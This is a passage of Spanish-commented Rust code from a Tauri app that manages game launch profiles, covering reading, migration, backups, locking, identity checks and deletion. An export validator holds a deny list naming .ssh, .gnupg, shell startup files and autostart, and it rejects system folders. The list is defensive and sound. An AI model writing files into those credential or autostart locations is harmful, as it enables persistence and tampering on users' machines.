                    "el formato nuevo".to_string()
                }
                Some(f) => format!("el formato «{}», que esta versión no conoce", f),
                None => "un `formato` que no es una cadena".to_string(),
            };
            return Err(format!(
                "El archivo de perfiles usa la clave antigua `profiles` pero declara {}. \
                 Esa combinación es contradictoria y no se va a tocarlo.",
                descrito
            ));
        }
    }

    // v2: clave `perfiles` (deliberadamente distinta de `profiles`).
    if obj.contains_key("perfiles") {
        // `profiles` y `perfiles` a la vez es contradictorio: no se adivina cuál manda.
        if obj.contains_key("profiles") {
            return Err(
                "El archivo de perfiles mezcla el formato antiguo y el nuevo \
                 (`profiles` y `perfiles` a la vez). No se va a tocarlo."
                    .to_string(),
            );
        }

        // F14: `formato` es obligatorio en v2 y tiene que ser exactamente el nuestro. Antes
        // era opcional, y un fichero sin `formato` se colaba como si lo declarara.
        let formato = obj.get("formato").and_then(|f| f.as_str()).ok_or_else(|| {
            "El archivo de perfiles usa el formato nuevo pero no declara `formato`. \
             No se va a tocarlo."
                .to_string()
        })?;
        if formato != COLECCION_FORMATO {
            return Err(format!(
                "El archivo de perfiles dice ser de formato «{}», que esta versión \
                 no conoce. No se va a tocarlo.",
                formato
            ));
        }

        let version = obj
            .get("version_coleccion")
            .and_then(|v| v.as_u64())
            .ok_or_else(|| {
                "El archivo de perfiles usa el formato nuevo pero no dice su versión de \
                 colección. No se va a tocarlo."
                    .to_string()
            })?;
        let version = u32::try_from(version).map_err(|_| {
            "La versión de colección del archivo de perfiles está fuera de rango.".to_string()
        })?;
        validar_version_coleccion(version)?;

        let mut data: ProfilesData = serde_json::from_value(value).map_err(|e| {
            format!(
                "El archivo de perfiles tiene el formato nuevo pero su contenido no es \
                 válido ({}).",
                e
            )
        })?;
        // Se deja explícita la versión de los históricos (1), sin subirla.
        normalizar_versiones_de_perfil(&mut data);
        // Versión futura o identidad contradictoria: se rechaza **antes** de escribir nada.
        validar_perfiles_de_la_coleccion(&data, "")?;
        // Un fichero v2 con cero perfiles es un estado real y distinto de «no hay fichero».
        let estado = if data.profiles.is_empty() {
            EstadoColeccion::VaciaV2
        } else {
            EstadoColeccion::V2
        };
        return Ok(ColeccionLeida {
            data,
            estado,
            crudo: Some(content.to_string()),
        });
    }

    // v1: clave `profiles`.
    if obj.contains_key("profiles") {
        // Se lee **antes** de mover `value`, para no quedarse con un préstamo vivo.
        let version_declarada = obj.get("version_coleccion").and_then(|v| v.as_u64());
        let mut data: ProfilesData = serde_json::from_value(value).map_err(|e| {
            format!(
                "El archivo de perfiles del formato antiguo no es válido ({}).",
                e
            )
        })?;
        normalizar_versiones_de_perfil(&mut data);
        validar_perfiles_de_la_coleccion(&data, "")?;
        // Una colección v1 con `version_coleccion` futura es contradictoria; se rechaza
        // antes de llegar a convertirla.
        if let Some(v) = version_declarada {
            let v = u32::try_from(v).unwrap_or(u32::MAX);
            validar_version_coleccion(v)?;
        }
        return Ok(ColeccionLeida {
            data,
            estado: EstadoColeccion::V1,
            crudo: Some(content.to_string()),
        });
    }

    Err(
        "El archivo de perfiles no tiene el formato de Thoriapp: no aparece la lista de \
         perfiles. No se va a tocarlo."
            .to_string(),
    )
}

/// Deja explícita la versión **efectiva** de cada perfil histórico, sin subirla.
///
/// Un perfil sin `version` es de la versión 1 y se marca como 1: es un archivo antiguo,
/// no un perfil que cumpla el contrato nuevo. Escribirlo así lo hace explícito en disco
/// (deja de depender del valor por defecto al releerlo) sin afirmar nada falso. Antes esta
/// función rellenaba con `PROFILE_SCHEMA_VERSION`, que al pasar a 2 habría ascendido en
/// masa todos los perfiles históricos a un contrato que no cumplen.
///
/// Un perfil que ya declara su versión **no se toca**, ni para subirla ni para bajarla.
fn normalizar_versiones_de_perfil(data: &mut ProfilesData) {
    for p in &mut data.profiles {
        if p.version.is_none() {
            p.version = Some(PROFILE_SCHEMA_VERSION_V1);
        }
    }
}

/// Valida **todos** los perfiles de una colección recién leída.
///
/// Se ejecuta al leer y antes de escribir: una versión futura o una combinación
/// contradictoria tiene que parar la operación **antes** de cualquier reserialización, o
/// una escritura posterior borraría campos que esta build no entiende.
fn validar_perfiles_de_la_coleccion(data: &ProfilesData, origen: &str) -> Result<(), String> {
    for p in &data.profiles {
        p.validar_coherencia().map_err(|e| format!("{}{}", origen, e))?;
    }
    Ok(())
}

/// Lee la colección del disco distinguiendo ausencia, vacío y error.
///
/// **No escribe, no convierte y no crea copias**: es la única lectura que deben usar los
/// comandos de consulta y de exportación. Antes degradaba a colección vacía; ahora un error
/// de lectura es un error, y la UI puede decirlo en vez de mostrar «no tienes perfiles».
fn leer_coleccion() -> Result<ColeccionLeida, String> {
    leer_coleccion_con(false)
}

/// Lee los perfiles para un consumidor de **solo lectura** (6.5.B.3, inventario).
///
/// Existe para no abrir `leer_coleccion` a todo el módulo: quien inventaría datos no debe
/// poder escribir. Devuelve los perfiles completos, no los de interfaz, porque el inventario
/// necesitará agrupar por identidad y no por lo que se enseña.
pub(crate) fn leer_coleccion_para_inventario() -> Result<Vec<PerfilParaUi>, String> {
    let leida = leer_coleccion()?;
    Ok(para_ui(&leida.data))
}

/// Igual que [`leer_coleccion`], pero puede dejar copia de un fichero ilegible.
///
/// La copia solo la pide la ruta que va a **escribir**: leer no puede tocar el disco. Antes
/// se copiaba siempre, y eso hacía que una simple lectura (una vista previa, o un test que
/// consultaba el directorio real) dejara `profiles.json.corrupt.bak` en la carpeta del
/// usuario sin que nada hubiera cambiado.
fn leer_coleccion_con(copiar_si_corrupto: bool) -> Result<ColeccionLeida, String> {
    let file = get_profiles_file();

    // No se usa `Path::exists`: devuelve `false` tanto si el fichero no está como si no se
    // puede consultar, y esa diferencia importa. Se pregunta leyendo; `NotFound` es la
    // única prueba de ausencia real.
    let content = match fs::read_to_string(&file) {
        Ok(c) => c,
        Err(e) if e.kind() == ErrorKind::NotFound => return Ok(ColeccionLeida::nueva_ausente()),
        Err(e) => {
            return Err(format!(
                "No se pudieron leer tus perfiles ({}) y no se va a escribir nada encima \
                 para no perderlos. Revisa los permisos de {}.",
                e,
                file.display()
            ))
        }
    };

    interpretar_coleccion(&content).map_err(|motivo| {
        // Solo un fichero **físicamente dañado** merece copia de rescate. Una versión
        // futura, un formato desconocido o una contradicción de esquema son ficheros
        // válidos que esta build no sabe interpretar: copiarlos como «corruptos» sería
        // tratar un dato bueno como basura. En esos casos se informa y no se escribe nada.
        if !copiar_si_corrupto || !es_corrupcion_fisica(&content) {
            return format!("{} No se va a escribir encima para no perderlo.", motivo);
        }
        // Un fichero dañado de verdad: se deja copia antes de que nada lo pise.
        let backup = file.with_extension("json.corrupt.bak");
        match escribir_copia_sin_pisar(&backup, &content) {
            Ok(CopiaPrevia::Creada) => format!(
                "{} Ya no se podía leer, y no se va a escribir encima para no perderlo. \
                 Se guardó una copia en {}",
                motivo,
                backup.display()
            ),
            Ok(CopiaPrevia::Reutilizada) => format!(
                "{} Ya no se podía leer, y no se va a escribir encima para no perderlo. \
                 Ya había una copia idéntica en {}",
                motivo,
                backup.display()
            ),
            Err(e) => format!(
                "{} Ya no se podía leer y no se va a escribir encima para no perderlo. \
                 No se pudo guardar copia en {}: {}",
                motivo,
                backup.display(),
                e
            ),
        }
    })
}

/// Resultado de dejar una copia de seguridad.
#[derive(Debug, PartialEq, Eq)]
enum CopiaPrevia {
    Creada,
    Reutilizada,
}

/// ¿El contenido es un fichero **dañado** (JSON roto), o un JSON válido que no se entiende?
///
/// Solo lo primero es corrupción física y merece copia. Lo segundo es un dato ajeno que
/// hay que conservar tal cual, sin etiquetarlo de corrupto.
fn es_corrupcion_fisica(content: &str) -> bool {
    serde_json::from_str::<serde_json::Value>(content).is_err()
}

/// Escribe una copia de seguridad sin pisar una que ya exista con otro contenido.
///
/// Sobrescribir en silencio una copia previa destruiría la única evidencia de un daño
/// anterior. Si la existente es idéntica se reutiliza; si es distinta se aborta.
fn escribir_copia_sin_pisar(destino: &Path, contenido: &str) -> Result<CopiaPrevia, String> {
    match fs::read_to_string(destino) {
        Ok(previo) if previo == contenido => return Ok(CopiaPrevia::Reutilizada),
        Ok(_) => {
            return Err(format!(
                "ya existe una copia distinta en {} y no se va a sobrescribir",
                destino.display()
            ))
        }
        Err(e) if e.kind() == ErrorKind::NotFound => {}
        Err(e) => return Err(e.to_string()),
    }
    write_atomic(destino, contenido).map_err(|e| e.to_string())?;
    Ok(CopiaPrevia::Creada)
}

/// Variante para operaciones que van a **escribir**.
///
/// Aborta si el fichero existente no se puede interpretar, para que un error de lectura
/// nunca se convierta en una escritura que borre lo que había.
fn load_profiles_data_para_editar() -> Result<ColeccionLeida, String> {
    // Aquí sí: es la ruta que va a escribir y un fichero ilegible debe quedar copiado.
    leer_coleccion_con(true)
}

/// Serializa la colección en el formato **v2** (`perfiles`).
fn serializar_coleccion(data: &ProfilesData) -> Result<String, String> {
    let mut perfiles = Vec::with_capacity(data.profiles.len());
    for p in &data.profiles {
        perfiles.push(p);
    }
    let doc = serde_json::json!({
        "formato": COLECCION_FORMATO,
        "version_coleccion": COLECCION_SCHEMA_VERSION,
        "perfiles": perfiles,
    });
    serde_json::to_string_pretty(&doc).map_err(|e| format!("Error al serializar: {}", e))
}

fn save_profiles_data(data: &ProfilesData) -> Result<(), String> {
    // Único punto que crea la carpeta: solo se llega aquí cuando de verdad se va a escribir.
    let dir = asegurar_dir_de_perfiles()?;
    let file = dir.join("profiles.json");
    let content = serializar_coleccion(data)?;

    write_atomic(&file, &content).map_err(|e| format!("Error al guardar: {}", e))?;

    Ok(())
}


// ==================== TRANSACCIÓN SOBRE profiles.json ====================

/// Cerrojo único de `profiles.json`.
///
/// Mismo patrón que `CERROJO_BENCHMARKS` / `CERROJO_COMPARACIONES`:
///
/// - Lo toma **la operación completa** (leer, mutar, generar id, copiar, escribir), no las
///   funciones de lectura/escritura sueltas. Así no hay adquisición recursiva, que en un
///   `Mutex` de `std` sería un interbloqueo.
/// - Es **intraproceso**. Dos instancias de Thoriapp sobre el mismo `config_dir` no quedan
///   coordinadas: es deuda conocida de la fase 9, igual que en benchmarks. No se disimula.
///
/// Sin él, dos guardados simultáneos leen la misma colección y el segundo pisa al primero:
/// el renombrado atómico evita un fichero a medias, **no** una actualización perdida.
static CERROJO_PERFILES: Mutex<()> = Mutex::new(());

/// Ejecuta una mutación de la colección dentro de la sección protegida.
///
/// Contrato de `f`: recibe la colección ya leída y validada, y la muta en sitio. Si
/// devuelve `Err`, **no se escribe nada**: no hay escritura parcial.
///
/// La copia previa a convertir v1→v2 se hace aquí dentro, y si falla se aborta la
/// conversión entera (no se escribe nada).
fn transaccion_perfiles<T, F>(f: F) -> Result<T, String>
where
    F: FnOnce(&mut ProfilesData) -> Result<T, String>,
{
    let _turno = CERROJO_PERFILES.lock().unwrap_or_else(|e| e.into_inner());

    let leida = load_profiles_data_para_editar()?;
    let ColeccionLeida {
        mut data,
        estado,
        crudo,
    } = leida;

    let resultado = f(&mut data)?;

    // La conversión v1→v2 solo ocurre aquí, dentro de la transacción y ya con una mutación
    // pedida por el usuario. Nunca al leer, exportar ni montar la interfaz.
    if estado == EstadoColeccion::V1 {
        copiar_original_antes_de_convertir(crudo.as_deref())?;
    }

    save_profiles_data(&data)?;
    Ok(resultado)
}

/// Deja el fichero original byte a byte antes de reescribirlo en formato v2.
///
/// Una sola copia con nombre fijo (`profiles.json.v1.bak`), no numerada sin fin. Si ya
/// existe se compara: si coincide con el original se reutiliza (ya hay red), y si **no**
/// coincide se aborta en vez de pisarla, porque sería la copia de otro estado y perderla
/// dejaría sin recuperación al usuario.
fn copiar_original_antes_de_convertir(crudo: Option<&str>) -> Result<(), String> {
    let original = crudo.ok_or_else(|| {
        "Se iba a convertir el archivo de perfiles pero no se tiene su contenido original. \
         No se convierte para no perder datos."
            .to_string()
    })?;

    let file = get_profiles_file();
    let copia = file.with_file_name(COPIA_PREVIA_V1);

    if copia.exists() {
        let existente = fs::read_to_string(&copia).map_err(|e| {
            format!(
                "Ya existe una copia de seguridad ({}) y no se pudo leer ({}). \
                 No se convierte el archivo para no perderla.",
                copia.display(),
                e
            )
        })?;
        if existente == original {
            // Coincide con el original: sirve como red, se reutiliza.
            return Ok(());
        }
        return Err(format!(
            "Ya hay una copia de seguridad en {} que NO coincide con el archivo actual, \
             así que una de las dos es más antigua. No se convierte ni se sobrescribe: \
             guarda una de las dos aparte y vuelve a intentarlo.",
            copia.display()
        ));
    }

    // Se escribe con el mismo mecanismo atómico y se comprueba después: si la copia no
    // ha quedado entera, no se convierte.
    write_atomic(&copia, original).map_err(|e| {
        format!(
            "No se pudo guardar la copia de seguridad previa ({}). \
             No se convierte el archivo de perfiles.",
            e
        )
    })?;

    let escrito = fs::read_to_string(&copia).map_err(|e| {
        format!(
            "La copia de seguridad no se puede releer ({}). No se convierte.",
            e
        )
    })?;
    if escrito != original {
        return Err(
            "La copia de seguridad no coincide con el original. No se convierte.".to_string(),
        );
    }

    Ok(())
}

/// Genera un id único **dentro de la sección protegida**.
///
/// Antes el id era `appid_segundos`, con precisión de segundos: dos guardados en el mismo
/// segundo producían el mismo id. Con él duplicado, `update_profile` tocaba el primero y
/// `delete_profile` borraba los dos. Ahora se comprueba la unicidad contra la colección
/// antes de aceptarlo.
fn id_unico(data: &ProfilesData, appid: u32, ahora: &str) -> String {
    let base = format!("{}_{}", appid, ahora.replace([':', ' ', '-'], ""));
    if !data.profiles.iter().any(|p| p.id == base) {
        return base;
    }
    let mut n: u32 = 2;
    loop {
        let candidato = format!("{}_{}", base, n);
        if !data.profiles.iter().any(|p| p.id == candidato) {
            return candidato;
        }
        n += 1;
    }
}

/// Ids que aparecen más de una vez en la colección.
///
/// Son datos históricos legítimos (se podían crear dos perfiles en el mismo segundo) y
/// **no se renumeran ni se borran**. Pero una operación por id sobre uno de ellos es
/// ambigua, así que se bloquea en vez de elegir uno al azar.
fn ids_ambiguos(data: &ProfilesData) -> std::collections::HashSet<String> {
    let mut vistos = std::collections::HashSet::new();
    let mut ambiguos = std::collections::HashSet::new();
    for p in &data.profiles {
        if !vistos.insert(p.id.clone()) {
            ambiguos.insert(p.id.clone());
        }
    }
    ambiguos
}

/// Se niega a operar por id si ese id está repetido.
fn comprobar_id_no_ambiguo(data: &ProfilesData, profile_id: &str) -> Result<(), String> {
    if ids_ambiguos(data).contains(profile_id) {
        return Err(format!(
            "Hay más de un perfil guardado con el identificador «{}» y no se puede saber a \
             cuál te refieres. No se ha cambiado nada. Exporta todos los perfiles y borra \
             el que sobre a mano.",
            profile_id
        ));
    }
    Ok(())
}

/// Comprueba que un perfil pertenece de verdad al juego indicado.
///
/// Es la **única** autoridad de esa decisión, y sustituye al filtro por `appid` que
/// comparaba `0 === 0` entre dos juegos externos distintos y dejaba cargar el perfil de
/// otro. Un perfil sin identidad acreditada no supera la comprobación: se conserva y se
/// exporta, pero no se carga en un juego que no ha demostrado ser el suyo.
/// Valida que un juego **puede** ser destino de un perfil.
///
/// Un juego sin identidad acreditada no puede serlo: guardar ahí dejaría un perfil que no
/// se puede cargar en ningún sitio, y el usuario no sabría por qué. Se dice explícitamente
/// en vez de aceptarlo en silencio.
fn validar_destino(juego: &IdentidadDeJuego) -> Result<(), String> {
    juego.validar()?;
    if matches!(juego, IdentidadDeJuego::SinIdentidad) {
        return Err(
            "Este juego no tiene una identidad acreditada, así que no se pueden guardar \
             perfiles para él. Se navega su ficha, pero guardar requiere que Rust acredite \
             qué juego es."
                .to_string(),
        );
    }
    Ok(())
}

/// El `appid` de un perfil de Steam tiene que coincidir con su identidad Steam.
///
/// Para un juego externo el `appid` es solo un dato técnico (normalmente 0) y no se
/// interpreta como identidad: no se convierte en Steam por tenerlo.
fn validar_appid_coherente_con_identidad(
    appid: u32,
    juego: &IdentidadDeJuego,
) -> Result<(), String> {
    if let IdentidadDeJuego::Steam { appid: de_steam } = juego {
        if *de_steam != appid {
            return Err(format!(
                "El juego es de Steam {} pero el perfil se está guardando con el AppID {}. \
                 No se va a guardar una contradicción.",
                de_steam, appid
            ));
        }
    }
    Ok(())
}

/// La comprobación que decide si un perfil pertenece a un juego concreto.
fn validar_identidad(perfil: &Profile, juego: &IdentidadDeJuego) -> Result<(), String> {
    let propia = perfil.identidad();

    if propia.clave().is_none() {
        return Err(format!(
            "«{}» no tiene una identidad de juego acreditada, así que no se puede cargar \
             en un juego concreto. Se conserva y se puede exportar.",
            perfil.name
        ));
    }
    if juego.clave().is_none() {
        return Err(
            "Ese juego no tiene una identidad acreditada: no se puede cargar nada en él."
                .to_string(),
        );
    }
    if !propia.acredita(juego) {
        return Err(format!(
            "«{}» es de otro juego y no se va a cargar aquí.",
            perfil.name
        ));
    }
    Ok(())
}

/// Calcula la lista para la interfaz: datos persistidos + derivados.
fn para_ui(data: &ProfilesData) -> Vec<PerfilParaUi> {
    let ambiguos = ids_ambiguos(data);
    data.profiles
        .iter()
        .map(|p| PerfilParaUi {
            perfil: p.clone(),
            juego_id: p.juego_id(),
            id_ambiguo: ambiguos.contains(&p.id),
        })
        .collect()
}

/// Calcula la ruta final de una exportación y comprueba que se puede usar.
///
/// Antes bastaba con que la carpeta existiera: se podía escribir en cualquier
/// sitio (`/etc`, `~/.config/autostart`, …). Un perfil exportado no debería
/// poder colocarse donde el sistema lo ejecute o lo cargue solo. Ahora la ruta
/// tiene que estar dentro de una carpeta donde el usuario guarda archivos.
fn resolve_export_path(raw: &str, default_name: &str) -> Result<PathBuf, String> {
    if raw.trim().is_empty() {
        return Err("No se indicó ninguna ruta de archivo.".to_string());
    }

    let mut path = redirect_from_home_root(expand_path(raw));

    // Si indicaron solo una carpeta, se crea el archivo dentro con un nombre por defecto
    if path.is_dir() {
        path = path.join(default_name);
    }

    if let Some(parent) = path.parent() {
        if !parent.as_os_str().is_empty() && !parent.is_dir() {
            // Se comprueba ANTES si la ubicación está permitida: si no lo está,
            // el mensaje útil es «no puedes exportar ahí», no «la carpeta no
            // existe» (que confundiría al usuario sobre el motivo real).
            check_export_destination(&path)?;

            // La carpeta por defecto que sugiere la interfaz (`~/Descargas`) no
            // existe en todas las instalaciones: el nombre depende del idioma del
            // sistema. Se crea, para que el valor por defecto no falle con «la
            // carpeta no existe». Si el permiso no da, el error lo dice.
            fs::create_dir_all(parent).map_err(|e| {
                io_error_message("No se pudo crear la carpeta de destino", parent, &e)
            })?;

            // Y si aun así no se pudo (algo la bloqueó), no se sigue adelante.
            if !parent.is_dir() {
                return Err(format!("La carpeta «{}» no existe.", parent.display()));
            }
        }
    }

    check_export_destination(&path)?;

    Ok(path)
}

/// Carpetas de configuración: aunque estén dentro de `$HOME`, escribir ahí es
/// justo lo que convierte un perfil exportado en algo que el sistema carga solo.
const BLOCKED_HOME_DIRS: &[&str] = &[
    ".config",
    ".local",
    ".ssh",
    ".gnupg",
    ".bashrc",
    ".profile",
    ".bash_profile",
    ".zshrc",
    ".xsessionrc",
    ".xinitrc",
    "autostart",
];

/// Comprueba que una ruta de exportación es un sitio razonable para un archivo
/// de datos del usuario.
///
/// Rechaza tres cosas:
///   - carpetas del sistema (`/etc`, `/usr`, `/tmp`…), donde escribir requiere
///     root o afecta a otros usuarios;
///   - carpetas de configuración del propio usuario (`.config`, `.local`, …);
///   - destinos que no son un archivo JSON.
///
/// No se siguen enlaces simbólicos hasta el final: si el archivo de destino es
/// un symlink, se resuelve y se valida el destino real, para no escribir a través
/// de él en un sitio prohibido.
fn check_export_destination(path: &Path) -> Result<(), String> {
    let home = dirs::home_dir()
        .and_then(|h| h.canonicalize().ok())
        .ok_or("No se pudo determinar tu carpeta personal.")?;
    check_export_destination_in(path, &home)
}

/// Igual que `check_export_destination` pero con `$HOME` explícito, para que los
/// tests ejerciten ESTA función y no una copia de su lógica.
fn check_export_destination_in(path: &Path, home: &Path) -> Result<(), String> {
    // Si el destino ya existe como symlink, se valida el archivo al que apunta.
    let efectivo = if path.symlink_metadata().map(|m| m.file_type().is_symlink()).unwrap_or(false) {
        path.canonicalize().unwrap_or_else(|_| path.to_path_buf())
    } else {
        path.to_path_buf()
    };

    // La extensión importa: un `.json` no lo ejecuta ni lo carga ningún sistema.
    let es_json = efectivo
        .extension()
        .and_then(|e| e.to_str())
        .map(|e| e.eq_ignore_ascii_case("json"))
        .unwrap_or(false);
    if !es_json {
        return Err("El archivo de exportación debe terminar en .json.".to_string());
    }

    if let Some(name) = efectivo.file_name().and_then(|n| n.to_str()) {
        if name.starts_with('.') {
            return Err("No se puede exportar a un archivo oculto.".to_string());
        }
    }

    // Referencia canónica de $HOME para comparar con `starts_with`.
    let home = home.to_path_buf();

    // La carpeta donde se va a escribir, ya resuelta.
    let destino = efectivo
        .parent()
        .map(|p| p.canonicalize().unwrap_or_else(|_| p.to_path_buf()))
        .unwrap_or_default();

    if destino.starts_with(&home) {
        // Dentro de casa: se bloquean las carpetas de configuración y autostart.
        let relativo = destino.strip_prefix(&home).unwrap_or(&destino);
        let primer_componente = relativo
            .components()
            .next()
            .and_then(|c| c.as_os_str().to_str())
            .unwrap_or("");

        if BLOCKED_HOME_DIRS.contains(&primer_componente) {
            return Err(format!(
                "No se puede exportar dentro de «{primer_componente}»: es una carpeta de configuración \
                 y el sistema podría cargar el archivo por su cuenta. Usa Descargas o una subcarpeta tuya."
            ));
        }

        // `..` disfrazado que acabara fuera no llega aquí (ya se resolvió arriba),
        // pero un componente oculto sí: `.config` dentro de una subcarpeta.
        if relativo.components().any(|c| {
            c.as_os_str()
                .to_str()
                .map(|s| BLOCKED_HOME_DIRS.contains(&s))
                .unwrap_or(false)
        }) {
            return Err(
                "La ruta pasa por una carpeta de configuración. Elige otra ubicación.".to_string(),
            );
        }

        // Dentro de casa se permite cualquier carpeta que no sea de configuración:
        // quitar cada nombre posible rompería usos legítimos (una carpeta propia,
        // un disco montado en casa, etc.).
        return Ok(());
    }

    // Fuera de casa: solo las carpetas de datos habituales del sistema.
    const SISTEMA_PERMITIDO: &[&str] = &["/tmp"];
    if SISTEMA_PERMITIDO.iter().any(|d| destino.starts_with(d)) {
        return Ok(());
    }

    Err(format!(
        "Solo se puede exportar dentro de tu carpeta personal o en {}. La ruta «{}» queda fuera.",
        SISTEMA_PERMITIDO.join(", "),
        destino.display()
    ))
}

// La firma es plana a propósito: es el contrato que invoca el frontend.
// Cambiarla por un struct obligaría a tocar api.ts y todos los llamadores.
#[allow(clippy::too_many_arguments)]
#[tauri::command]
pub fn save_profile(
    // Juego en el que se guarda, con su identidad **acreditada por Rust**. Es obligatorio:
    // sin él no hay forma de saber a qué juego pertenece el perfil, y guardarlo «sin
    // identidad» en silencio dejaría un perfil que después no se puede cargar en ningún
    // sitio. Un juego sin identidad acreditada no se puede guardar (ver `validar_destino`).
    juego: IdentidadDeJuego,
    name: String,
    appid: u32,
    game_name: String,
    enabled_params: Vec<bool>,
    selected_community_recs: Vec<usize>,
    selected_engine_recs: Vec<usize>,
    force_proton: bool,
    expert_mode: bool,
    manual_command: Option<String>,
    use_manual_command: bool,
    notes: Option<String>,
    // Comando exacto confirmado en el editor. Se guarda tal cual y es lo que se muestra al
    // leer el perfil: no se reconstruye, así que no puede diferir de lo que se vio.
    command: Option<String>,
) -> Result<Profile, String> {
    // El destino se valida antes de tocar el disco: un juego sin identidad acreditada no
    // admite perfiles, y decirlo aquí evita crear uno huérfano por la puerta de atrás.
    validar_destino(&juego)?;
    validar_appid_coherente_con_identidad(appid, &juego)?;

    // Se valida antes de tocar el disco: el comando manual que llega aquí puede
    // venir de un perfil que se acaba de importar.
    if use_manual_command {
        if let Some(cmd) = manual_command.as_deref().filter(|c| !c.trim().is_empty()) {
            check_manual_command(cmd)?;
        }
    }

    // Toda la operación —leer, decidir el id, insertar y escribir— va dentro de la sección
    // protegida. Generarlo fuera permitiría que dos guardados simultáneos eligieran el mismo
    // id y que uno de los dos desapareciera.
    transaccion_perfiles(|data| {
        let now = chrono::Local::now().format("%Y-%m-%d %H:%M:%S").to_string();
        let next_order = data.profiles.iter().map(|p| p.order).max().unwrap_or(0) + 1;

        let profile = Profile {
            id: id_unico(data, appid, &now),
            name,
            appid,
            game_name,
            enabled_params,
            selected_community_recs,
            selected_engine_recs,
            force_proton,
            expert_mode,
            manual_command,
            use_manual_command,
            notes,
            command,
            created_at: now.clone(),
            updated_at: now,
            order: next_order,
            // Perfil nuevo con contrato de identidad: versión 2. Las versiones de los
            // perfiles históricos no se tocan.
            version: Some(PROFILE_SCHEMA_VERSION),
            identidad: Some(juego.clone()),
        };

        data.profiles.push(profile.clone());
        Ok(profile)
    })
}

/// Lee los perfiles para la interfaz: incluye `juego_id` ya derivado.
#[tauri::command]
pub fn load_profiles() -> Result<Vec<PerfilParaUi>, String> {
    let leida = leer_coleccion()?;
    Ok(para_ui(&leida.data))
}

/// Comprueba que un perfil concreto se puede cargar en un juego concreto.
///
/// Es la puerta de la **carga**: el frontend no decide por su cuenta si un perfil es de
/// este juego ni si es ambiguo. Devuelve el perfil ya validado, con su comando, para que se
/// aplique exactamente el que se comprobó.
///
/// Rechaza, con un motivo distinto en cada caso:
/// - el id no existe,
/// - el id está repetido (no se sabe cuál es),
/// - el perfil no tiene identidad acreditada,
/// - la identidad del juego destino no está acreditada,
/// - las identidades no coinciden (perfil de otro juego).
///
/// No modifica nada y no escribe: es una consulta.
#[tauri::command]
pub fn validar_carga_de_perfil(
    profile_id: String,
    juego: IdentidadDeJuego,
) -> Result<PerfilParaUi, String> {
    juego.validar().map_err(|e| {
        format!(
            "No se puede cargar un perfil en este juego: {}. No se ha cambiado nada.",
            e
        )
    })?;

    let leida = leer_coleccion()?;
    let data = &leida.data;

    comprobar_id_no_ambiguo(data, &profile_id)?;

    let perfil = data
        .profiles
        .iter()
        .find(|p| p.id == profile_id)
        .ok_or_else(|| {
            "Ese perfil ya no existe. No se ha cambiado nada.".to_string()
        })?;

    // Sin identidad no se puede afirmar a qué juego pertenece, ni siquiera que sea del
    // juego abierto. Dos «sin identidad» **no** se consideran iguales.
    let identidad_perfil = perfil.identidad.as_ref().ok_or_else(|| {
        format!(
            "El perfil «{}» no tiene una identidad acreditada, así que no se puede \
             comprobar a qué juego pertenece. No se puede cargar aquí; sí puedes copiar su \
             comando.",
            perfil.name
        )
    })?;

    if !identidad_perfil.acredita(&juego) {
        return Err(format!(
            "El perfil «{}» es de otro juego y no se puede cargar en este. \
             No se ha cambiado nada.",
            perfil.name
        ));
    }

    Ok(PerfilParaUi {
        juego_id: perfil.juego_id(),
        id_ambiguo: false,
        perfil: perfil.clone(),
    })
}

#[tauri::command]
pub fn delete_profile(profile_id: String) -> Result<(), String> {
    transaccion_perfiles(|data| {
        // Antes esto era un `retain`: con dos perfiles del mismo id se borraban **los dos**.
        comprobar_id_no_ambiguo(data, &profile_id)?;
        let antes = data.profiles.len();
        data.profiles.retain(|p| p.id != profile_id);
        if data.profiles.len() == antes {
            return Err("Perfil no encontrado".to_string());
        }
        Ok(())
    })
}

/// Resultado de borrar todos los perfiles de un juego.
///
/// Se devuelve **lo que se borró de verdad**, contado dentro de la misma transacción, para
/// que la interfaz actualice la colección con el resultado y no con lo que creía que iba a
/// pasar.
#[derive(Debug, Clone, Serialize)]
pub struct PerfilesBorrados {
    /// Perfiles que se eliminaron (los que estaban en la colección y coincidían).
    pub eliminados: usize,
    /// Perfiles que quedan en la colección tras el borrado.
    pub restantes: usize,
    /// Clave canónica del juego cuyos perfiles se borraron (la calcula Rust).
    pub juego_id: String,
    /// Identificadores **efectivamente eliminados**. Es la prueba de *qué* se borró, no solo
    /// de cuántos: el frontend retira esas referencias exactas.
    pub ids_eliminados: Vec<String>,
}

/// Borra **todos** los perfiles de un juego, en una sola transacción.
///
/// Garantías:
///
/// - Un único comando y una única escritura atómica: no hay borrado parcial. O se borran
///   todos los confirmados que coinciden, o no se toca nada.
/// - Se compara por **identidad estructurada** con el contrato existente
///   ([`IdentidadDeJuego::acredita`]); nunca por nombre, AppID aproximado ni ruta. Un juego
///   sin identidad acreditada no puede borrar nada.
/// - La ambigüedad de ids se evalúa **solo sobre los perfiles de este juego**: un duplicado
///   entre perfiles ajenos (por ejemplo, dos históricos de otro juego) no impide borrar un
///   grupo inequívoco, porque esa operación no depende de elegir entre ellos.
/// - Los perfiles históricos sin asociación no se tocan: no pertenecen a ningún juego
///   acreditado.
/// - El conjunto confirmado se compara con el conjunto actual **dentro** de la transacción y
///   bajo el mismo cerrojo ([`CERROJO_PERFILES`]). Se exige **igualdad exacta de conjuntos**,
///   no de tamaño: sustituir un perfil por otro dejando el mismo número también aborta.
///
/// `ids_confirmados` son los identificadores exactos que el usuario vio y confirmó: además
/// de proteger la correspondencia, se devuelven tal cual en [`PerfilesBorrados`]. Deben ser
/// únicos y no vacíos.
#[tauri::command]
pub fn borrar_perfiles_del_juego(
    juego: IdentidadDeJuego,
    ids_confirmados: Vec<String>,
) -> Result<PerfilesBorrados, String> {
    if juego.validar().is_err() {
        return Err(
            "Esa identidad de juego no es válida, así que no se puede saber qué perfiles \
             borrar. No se ha cambiado nada."
                .to_string(),
        );
    }
    if !juego.acredita(&juego) {
        return Err(
            "Ese juego no tiene una identidad acreditada: no se pueden borrar «sus» perfiles \
             sin poder demostrar que son suyos. No se ha cambiado nada."
                .to_string(),
        );
    }
    // Sin clave canónica no hay forma de nombrar el conjunto sin inventarla.
    let Some(juego_id) = juego.clave() else {
        return Err(
            "Ese juego no tiene una identidad acreditada: no se ha cambiado nada.".to_string(),
        );
    };

    borrar_grupo_de_perfiles(Some(juego), juego_id, ids_confirmados)
}

/// Elimina exclusivamente el conjunto confirmado de perfiles sin clave acreditada.
#[tauri::command]
pub fn borrar_perfiles_sin_asociacion(
    ids_confirmados: Vec<String>,
) -> Result<PerfilesSinAsociacionBorrados, String> {
    let resultado = borrar_grupo_de_perfiles(None, String::new(), ids_confirmados)?;
